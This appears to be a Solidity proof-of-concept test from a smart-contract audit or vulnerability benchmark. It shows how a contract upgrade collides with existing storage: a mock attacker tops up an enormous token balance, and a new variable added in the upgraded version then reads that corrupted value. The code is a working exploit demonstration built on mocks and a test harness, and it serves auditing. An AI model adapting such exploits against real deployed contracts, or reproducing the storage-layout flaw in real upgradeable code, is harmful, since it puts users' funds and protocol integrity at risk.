// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";
import "../MockERC721.sol";
import "../src/BlueprintV5.sol";

contract BlueprintV6Mock_9107_L02_r2 is BlueprintV5 {
    uint256 public newVar;
}

contract Exploit_9107_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _victim(attacker);
        _protocol(address(blueprint));

        mockToken.mint(attacker, type(uint256).max);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(attacker);
        blueprint.userTopUp(address(mockToken), type(uint256).max);

        assertEq(blueprint.userTopUpMp(attacker, address(mockToken)), type(uint256).max);

        BlueprintV6Mock_9107_L02_r2 v6 = new BlueprintV6Mock_9107_L02_r2();
        blueprint.upgradeToAndCall(address(v6), "");

        assertEq(
            BlueprintV6Mock_9107_L02_r2(address(blueprint)).newVar(),
            type(uint256).max,
            "newVar not corrupted"
        );
    }
}
